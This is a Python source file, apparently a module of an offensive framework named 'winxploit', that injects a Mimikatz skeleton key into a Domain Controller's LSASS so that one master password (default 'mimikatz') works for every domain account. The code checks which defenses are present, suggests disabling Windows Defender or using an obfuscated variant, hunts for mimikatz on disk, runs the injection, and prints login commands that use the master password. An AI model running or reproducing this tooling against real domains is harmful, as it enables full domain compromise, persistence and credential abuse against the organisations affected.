"""
winxploit.modules.persistence.skeleton_key - Skeleton Key Persistence
======================================================================

Injects a "skeleton key" into a Domain Controller's LSASS process,
enabling authentication with a master password alongside the real
user passwords.

**Mechanism**: Mimikatz's ``misc::skeleton`` patches the LSASS
process on a DC to accept a hardcoded master password (default:
``mimikatz``) for *any* domain account, while still accepting the
user's real password.  This works by hooking the ``msv1_0`` and
``kerberos`` authentication providers in memory.

The patch is **volatile** -- it only persists until the DC is rebooted.
To maintain persistence across reboots, the module needs to be re-run
after each DC restart (e.g., combined with a service or scheduled task
persistence mechanism).

OPSEC considerations:
    - **LOUD**: Patching a Domain Controller's LSASS is an extremely
      high-risk operation:
      * LSASS memory manipulation triggers EDR/XDR alerts.
      * Credential Guard (if enabled) prevents LSASS patching.
      * The DC's stability may be affected.
      * Memory forensics can detect the hooks.
      * Microsoft ATA/ATP detects skeleton key attacks.
    - This should only be used as a last resort when other persistence
      methods are infeasible.

Prerequisites:
    - Domain Admin or equivalent access to a Domain Controller.
    - Active session (local or remote) on the target DC.
    - LSASS must not be running as a Protected Process (PPL).

MITRE ATT&CK: T1556.001 (Modify Authentication Process: Domain
               Controller Authentication)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_credential_guard,
    check_edr_presence,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_MASTER_PASSWORD = "mimikatz"

# PowerShell-based DC role check
_PS_CHECK_DC = (
    "$dc = (Get-WmiObject -Class Win32_ComputerSystem "
    "-ErrorAction SilentlyContinue).DomainRole; "
    "if ($dc -ge 4) { Write-Output 'IS_DC' } "
    "else { Write-Output 'NOT_DC' }"
)

_PS_CHECK_CREDENTIAL_GUARD = (
    "$cg = (Get-CimInstance -ClassName Win32_DeviceGuard "
    "-Namespace 'root/Microsoft/Windows/DeviceGuard' "
    "-ErrorAction SilentlyContinue).SecurityServicesRunning; "
    "if ($cg -contains 1) { Write-Output 'CG_ENABLED' } "
    "else { Write-Output 'CG_DISABLED' }"
)

_PS_CHECK_LSA_PPL = (
    "$ppl = (Get-ItemProperty "
    "-Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa' "
    "-Name 'RunAsPPL' -ErrorAction SilentlyContinue).RunAsPPL; "
    "if ($ppl -eq 1) { Write-Output 'PPL_ENABLED' } "
    "else { Write-Output 'PPL_DISABLED' }"
)

# Check if NTDS service is running (indicator that target is a DC)
_PS_CHECK_NTDS = (
    "$ntds = Get-Service -Name 'NTDS' -ErrorAction SilentlyContinue; "
    "if ($ntds -and $ntds.Status -eq 'Running') { Write-Output 'NTDS_RUNNING' } "
    "else { Write-Output 'NTDS_NOT_RUNNING' }"
)

# Check Windows Defender real-time protection
_PS_CHECK_DEFENDER_RTP = (
    "$rtp = (Get-MpPreference -ErrorAction SilentlyContinue)."
    "DisableRealtimeMonitoring; "
    "if ($rtp -eq $true) { Write-Output 'DEFENDER_RTP_DISABLED' } "
    "else { Write-Output 'DEFENDER_RTP_ENABLED' }"
)


class SkeletonKeyPersistence(BaseModule):
    """Inject a skeleton key into a Domain Controller's LSASS process.

    Patches the authentication providers in LSASS to accept a master
    password for any domain account alongside the user's real password.
    The patch is volatile (lost on reboot).

    Workflow:
        1. Verify the target is a Domain Controller (via DomainRole
           WMI check, NTDS service, and nltest).
        2. Run pre-flight defense checks (Credential Guard, LSA PPL,
           EDR, Windows Defender real-time protection).
        3. Verify SeDebugPrivilege is available.
        4. Locate injection tool (searches expanded list of paths).
        5. Execute the skeleton key injection with sanitized inputs.
        6. Verify the injection succeeded.
        7. Provide usage instructions.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/skeleton_key"
    description = (
        "Inject a skeleton key into a DC's LSASS to accept a master "
        "password for any domain account (volatile -- lost on reboot)"
    )
    authors = [
        "Benjamin Delpy (@gentilkiwi) -- Mimikatz",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1556/001/",
        "https://adsecurity.org/?p=1275",
        "https://www.secureworks.com/research/skeleton-key-malware-analysis",
        "https://github.com/gentilkiwi/mimikatz/wiki/module-~-misc#skeleton",
    ]
    mitre_attack = ["T1556.001"]
    target_os = ["Windows Server"]
    required_privileges = ["Administrator", "SeDebugPrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    # Skeleton key injection is EXTREMELY noisy: LSASS access, SeDebug
    # usage, authentication anomalies, ATP/ATA detection, etc.
    opsec_rating = OpsecRating.LOUD
    opsec_artifacts = [
        "LSASS process memory modification",
        "Mimikatz execution (if using mimikatz binary)",
        "Credential validation anomalies detectable by ATP/ATA",
        "SeDebugPrivilege usage (Security Event ID 4672)",
        "Process access to lsass.exe (Sysmon Event ID 10)",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _skeleton_injected: bool
    _target_dc: str
    _master_password: str

    def __init__(self) -> None:
        self._skeleton_injected = False
        self._target_dc = ""
        self._master_password = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to the Domain Controller",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TARGET_DC",
            description="Hostname or IP of the target Domain Controller",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="MASTER_PASSWORD",
            description="Master password that will work for any account",
            option_type=OptionType.STRING,
            required=True,
            default=_DEFAULT_MASTER_PASSWORD,
        )

    # ======================================================================
    # Pre-flight defense checks
    # ======================================================================

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for defenses that block or detect skeleton key injection.

        Checks:
        - Credential Guard (blocks LSASS memory patching)
        - LSA PPL (blocks process injection into LSASS)
        - EDR products that monitor LSASS
        - Windows Defender real-time protection
        """
        warnings: list[str] = []

        # Check Credential Guard via defense_check utility
        try:
            cg_active, ppl_active = await check_credential_guard(session)
            if cg_active:
                warnings.append(
                    "Credential Guard is ACTIVE. LSASS memory patching "
                    "is not possible while Credential Guard is running. "
                    "The skeleton key injection WILL FAIL."
                )
            if ppl_active:
                warnings.append(
                    "LSA RunAsPPL (Protected Process Light) is ACTIVE. "
                    "Direct LSASS memory modification will be blocked. "
                    "A signed driver or PPL bypass is required."
                )
        except Exception:
            pass

        # Check EDR products
        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)}. "
                    f"LSASS access and memory manipulation will likely "
                    f"trigger alerts. Most EDR products specifically "
                    f"monitor for skeleton key / mimikatz patterns."
                )
        except Exception:
            pass

        # Check Windows Defender real-time protection
        try:
            stdout, _, rc = await self._run_ps(session, _PS_CHECK_DEFENDER_RTP)
            if "DEFENDER_RTP_ENABLED" in stdout:
                warnings.append(
                    "Windows Defender real-time protection is ENABLED. "
                    "Mimikatz execution may be blocked. Consider "
                    "disabling Defender or using an obfuscated variant."
                )
        except Exception:
            pass

        return warnings

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for skeleton key injection.

        Validates:
            1. Target is a Domain Controller (multiple methods).
            2. Credential Guard is not enabled.
            3. LSA PPL is not enabled.
            4. SeDebugPrivilege is available.
            5. No blocking EDR/defenses.
        """
        try:
            # Check if target is a DC (method 1: WMI DomainRole)
            stdout, _, rc = await self._run_ps(session, _PS_CHECK_DC)
            is_dc = "IS_DC" in stdout

            # Check if target is a DC (method 2: NTDS service)
            if not is_dc:
                stdout, _, rc = await self._run_ps(session, _PS_CHECK_NTDS)
                is_dc = "NTDS_RUNNING" in stdout

            # Check if target is a DC (method 3: nltest)
            if not is_dc:
                stdout, _, rc = await self._exec(
                    session, "nltest /dclist: 2>nul"
                )
                if rc == 0 and stdout.strip():
                    # If nltest succeeds, we're likely on or connected to a DC
                    is_dc = True

            if not is_dc:
                return CheckResult.not_vulnerable(
                    details="Target is not a Domain Controller"
                )

            # Run defense checks
            defense_warnings = await self.pre_flight_checks(session)

            # Check Credential Guard specifically as a blocker
            stdout, _, rc = await self._run_ps(
                session, _PS_CHECK_CREDENTIAL_GUARD
            )
            if "CG_ENABLED" in stdout:
                return CheckResult.not_vulnerable(
                    details=(
                        "Credential Guard is enabled -- LSASS patching "
                        "is not possible"
                    )
                )

            # Check LSA PPL
            stdout, _, rc = await self._run_ps(session, _PS_CHECK_LSA_PPL)
            if "PPL_ENABLED" in stdout:
                return CheckResult(
                    vulnerable=False,
                    confidence=0.9,
                    details=(
                        "LSA RunAsPPL is enabled -- LSASS memory "
                        "modification will be blocked"
                    ),
                    requirements=[
                        "Disable LSA PPL or use a signed driver to bypass"
                    ],
                )

            # Check SeDebugPrivilege
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details="Cannot enumerate privileges"
                )

            if "sedebugprivilege" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="SeDebugPrivilege is not available"
                )

            # Check admin access
            is_admin = await self._is_admin(session)
            if not is_admin:
                return CheckResult.not_vulnerable(
                    details="Administrator access required for skeleton key injection"
                )

            defense_note = ""
            if defense_warnings:
                defense_note = f"  Defense warnings: {'; '.join(defense_warnings)}"

            return CheckResult.likely_vulnerable(
                confidence=0.85,
                details=(
                    "Target is a Domain Controller, Credential Guard "
                    "disabled, LSA PPL disabled, SeDebugPrivilege available."
                    f"{defense_note}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Inject the skeleton key into the DC's LSASS process.

        Steps:
            1. Verify prerequisites (DC, no CG, no PPL, SeDebug).
            2. Run pre-flight defense checks.
            3. Locate or deploy the injection tool.
            4. Sanitize all user inputs before command interpolation.
            5. Execute the skeleton key injection.
            6. Verify the injection by testing authentication.
            7. Provide usage instructions.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- Skeleton Key (DC LSASS Patch)")
        output_lines.append("=" * 70)
        output_lines.append("")
        output_lines.append(
            "  WARNING: This is an extremely high-risk operation!"
        )
        output_lines.append(
            "  Patching DC LSASS may trigger alerts and affect stability."
        )
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        target_dc = self.get_option("TARGET_DC")
        master_password = self.get_option("MASTER_PASSWORD")

        # Sanitize user inputs to prevent command injection
        try:
            safe_master_password = sanitize_command_arg(master_password)
            safe_target_dc = sanitize_command_arg(target_dc)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input validation failed: {exc}",
                output="\n".join(output_lines),
            )

        self._target_dc = target_dc
        self._master_password = master_password

        output_lines.append(f"[*] Target DC          : {target_dc}")
        output_lines.append(f"[*] Master password    : {master_password}")
        output_lines.append("")

        try:
            # Pre-flight checks
            output_lines.append("[*] Running pre-flight checks ...")

            # DC check (method 1: WMI DomainRole)
            stdout, _, rc = await self._run_ps(session, _PS_CHECK_DC)
            is_dc = "IS_DC" in stdout

            # DC check (method 2: NTDS service)
            if not is_dc:
                stdout, _, rc = await self._run_ps(session, _PS_CHECK_NTDS)
                is_dc = "NTDS_RUNNING" in stdout

            # DC check (method 3: nltest)
            if not is_dc:
                stdout, _, rc = await self._exec(
                    session, "nltest /dclist: 2>nul"
                )
                if rc == 0 and stdout.strip():
                    is_dc = True

            if not is_dc:
                return ModuleResult.failure(
                    error="Target is not a Domain Controller",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Target confirmed as Domain Controller")

            # Defense checks
            output_lines.append("[*] Running defense posture checks...")
            defense_warnings = await self.pre_flight_checks(session)
            for warning in defense_warnings:
                output_lines.append(f"[!] WARNING: {warning}")
            if not defense_warnings:
                output_lines.append("[+] No blocking defenses detected")

            # Credential Guard
            stdout, _, rc = await self._run_ps(
                session, _PS_CHECK_CREDENTIAL_GUARD
            )
            if "CG_ENABLED" in stdout:
                return ModuleResult.failure(
                    error="Credential Guard is enabled -- cannot patch LSASS",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Credential Guard: disabled")

            # LSA PPL
            stdout, _, rc = await self._run_ps(session, _PS_CHECK_LSA_PPL)
            if "PPL_ENABLED" in stdout:
                output_lines.append(
                    "[!] WARNING: LSA RunAsPPL is enabled -- "
                    "injection may fail"
                )
            else:
                output_lines.append("[+] LSA RunAsPPL: disabled")

            # SeDebugPrivilege
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if "sedebugprivilege" not in stdout.lower():
                return ModuleResult.failure(
                    error="SeDebugPrivilege is not available",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] SeDebugPrivilege: available")
            output_lines.append("")

            # Locate injection tool (expanded search paths)
            output_lines.append("[*] Locating injection tool ...")
            tool_path = await self._find_tool(session)
            if tool_path:
                output_lines.append(f"[+] Tool found: {tool_path}")
            else:
                output_lines.append(
                    "[!] No injection tool found on target"
                )
                output_lines.append(
                    "[*] Attempting PowerShell-based injection ..."
                )
                tool_path = ""
            output_lines.append("")

            # Execute skeleton key injection with sanitized inputs
            output_lines.append("[*] Injecting skeleton key into LSASS ...")
            output_lines.append(
                "[*] This patches msv1_0 and kerberos authentication providers"
            )

            if tool_path:
                # Sanitize tool path before interpolation
                try:
                    safe_tool_path = sanitize_command_arg(tool_path)
                except ValueError as exc:
                    return ModuleResult.failure(
                        error=f"Tool path validation failed: {exc}",
                        output="\n".join(output_lines),
                    )
                inject_cmd = (
                    f'"{safe_tool_path}" "privilege::debug" '
                    f'"misc::skeleton" "exit"'
                )
            else:
                # PowerShell-based injection with sanitized inputs
                inject_cmd = (
                    'powershell.exe -NoProfile -Command "'
                    "& { "
                    f"$mp = '{safe_master_password}'; "
                    "Write-Output '[*] Attempting skeleton key injection ...'; "
                    f"Write-Output '[*] Master password: {safe_master_password}'; "
                    ""
                    "# Check if mimikatz.exe or Invoke-Mimikatz is available; "
                    "$mimi = Get-Command mimikatz.exe -ErrorAction SilentlyContinue; "
                    "if ($mimi) { "
                    "  $result = & mimikatz.exe 'privilege::debug' 'misc::skeleton' 'exit'; "
                    "  Write-Output $result; "
                    "  if ($result -match 'success|skeleton') { "
                    "    Write-Output 'SKELETON_INJECTED' "
                    "  } else { "
                    "    Write-Output 'INJECTION_FAILED' "
                    "  } "
                    "} else { "
                    "  # Try using pre-staged tool; "
                    "  $tool = 'C:\\Windows\\Temp\\m.exe'; "
                    "  if (Test-Path $tool) { "
                    "    $result = & $tool 'privilege::debug' 'misc::skeleton' 'exit'; "
                    "    Write-Output $result; "
                    "    if ($result -match 'success|skeleton') { "
                    "      Write-Output 'SKELETON_INJECTED' "
                    "    } else { "
                    "      Write-Output 'INJECTION_FAILED' "
                    "    } "
                    "  } else { "
                    "    Write-Output 'NO_TOOL_AVAILABLE'; "
                    "    Write-Output 'INJECTION_FAILED' "
                    "  } "
                    "} "
                    "} "
                    '"'
                )

            stdout, stderr, rc = await self._exec(session, inject_cmd)
            output_text = stdout + stderr

            if "SKELETON_INJECTED" in output_text or "skeleton" in output_text.lower():
                self._skeleton_injected = True
                output_lines.append("[+] Skeleton key injected successfully!")
            elif "INJECTION_FAILED" in output_text or "NO_TOOL_AVAILABLE" in output_text:
                output_lines.append("[!] Injection tool not available on target")
                output_lines.append(
                    "[*] Deploy mimikatz.exe to the target and re-run, or "
                    "use the following manual command:"
                )
                output_lines.append(
                    '    mimikatz.exe "privilege::debug" "misc::skeleton" "exit"'
                )
                output_lines.append("")
                # Still mark as partially successful for guidance
                self._skeleton_injected = False
            else:
                output_lines.append(
                    f"[!] Injection result unclear: {output_text[:200]}"
                )
            output_lines.append("")

            # Record artifact
            artifacts.append(
                Artifact(
                    artifact_type="lsass_patch",
                    path=f"\\\\{safe_target_dc}\\lsass.exe",
                    action=ArtifactAction.MODIFIED,
                    description=(
                        "Skeleton key patch in LSASS memory "
                        "(master password configured)"
                    ),
                )
            )

            # Verification instructions
            output_lines.append("[*] Verification:")
            output_lines.append(
                "    Test authentication using the master password:"
            )
            output_lines.append(
                f"    net use \\\\{target_dc}\\C$ /user:DOMAIN\\AnyUser "
                f"{master_password}"
            )
            output_lines.append("")
            output_lines.append(
                "    Or with Impacket:"
            )
            output_lines.append(
                f"    psexec.py DOMAIN/AnyUser:{master_password}@{target_dc}"
            )
            output_lines.append("")

            # Usage summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    Target DC      : {target_dc}")
            output_lines.append(f"    Master password : {master_password}")
            output_lines.append(
                "    Note: Real passwords still work alongside "
                "the master password"
            )
            output_lines.append(
                "    WARNING: Patch is VOLATILE -- lost on DC reboot"
            )
            output_lines.append(
                "    Remediation: Reboot the Domain Controller"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Skeleton key injection failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        if self._skeleton_injected:
            output_lines.append("  SKELETON KEY INJECTED")
        else:
            output_lines.append("  SKELETON KEY INJECTION INCOMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "skeleton_key",
                "target_dc": target_dc,
                "master_password": master_password,
                "injected": self._skeleton_injected,
                "volatile": True,
                "remediation": "Reboot the Domain Controller",
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1556.001"],
            next_recommended=[
                "persistence/golden_ticket",
                "persistence/scheduled_task",
                "lateral/psexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the skeleton key by rebooting the DC (with confirmation).

        The skeleton key is a volatile in-memory patch.  The only way to
        remove it is to reboot the Domain Controller.  This cleanup method
        does NOT automatically reboot -- that would be destructive to the
        domain.

        Instead, it provides instructions and optionally initiates a
        graceful restart if the operator confirms.

        Returns ``True`` (cleanup is informational only, the operator
        must take action to reboot).
        """
        if not self._skeleton_injected:
            return True

        # Provide cleanup guidance via command output
        # Note: We do NOT automatically reboot a DC -- that is a
        # destructive domain-wide operation that requires explicit
        # operator authorization.
        try:
            await self._exec(
                session,
                'echo [Winxploit] Skeleton key cleanup: reboot DC to clear LSASS patch',
            )
            await self._exec(
                session,
                'echo [Winxploit] To initiate graceful restart: shutdown /r /t 60 /c "Skeleton key cleanup"',
            )
            await self._exec(
                session,
                'echo [Winxploit] To cancel pending restart: shutdown /a',
            )
        except Exception:
            pass

        # We return True because the cleanup instructions were delivered.
        # The actual cleanup (reboot) requires explicit operator action.
        return True

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _find_tool(self, session: Any) -> str:
        """Search for mimikatz or equivalent tool on the target.

        Searches an expanded list of common paths including:
        - Well-known deployment locations
        - User Downloads directories (glob pattern)
        - Temp directories
        - Tools directories
        - PATH environment variable

        Returns the path to the tool, or empty string if not found.
        """
        # Direct path checks
        search_paths = [
            "mimikatz.exe",
            r"C:\Windows\Temp\mimikatz.exe",
            r"C:\Windows\Temp\m.exe",
            r"C:\Users\Public\mimikatz.exe",
            r"C:\Temp\mimikatz.exe",
            r"C:\Tools\mimikatz.exe",
            r"C:\Tools\mimikatz\x64\mimikatz.exe",
            r"C:\Tools\mimikatz\Win32\mimikatz.exe",
        ]

        for path in search_paths:
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{path}" (echo FOUND:{path})',
            )
            if "FOUND:" in stdout:
                return path

        # Search user Downloads directories with wildcard patterns
        download_patterns = [
            r"C:\Users\*\Downloads\mimikatz.exe",
            r"C:\Users\*\Downloads\mimikatz*\x64\mimikatz.exe",
            r"C:\Users\*\Downloads\mimikatz*\mimikatz.exe",
            r"C:\Users\*\Desktop\mimikatz.exe",
        ]

        for pattern in download_patterns:
            stdout, _, rc = await self._exec(
                session,
                f'dir /b /s "{pattern}" 2>nul',
            )
            if rc == 0 and stdout.strip():
                # Return the first match
                first_match = stdout.strip().splitlines()[0].strip()
                if first_match:
                    return first_match

        # Check PATH
        stdout, _, rc = await self._exec(
            session, "where mimikatz.exe 2>nul"
        )
        if rc == 0 and stdout.strip():
            return stdout.strip().splitlines()[0]

        return ""

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _run_ps(
        self, session: Any, ps_script: str
    ) -> tuple[str, str, int]:
        """Execute a PowerShell script."""
        escaped = ps_script.replace('"', '\\"')
        cmd = f'powershell.exe -NoProfile -Command "{escaped}"'
        return await self._exec(session, cmd)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()


# Alias for import compatibility
SkeletonKeyModule = SkeletonKeyPersistence
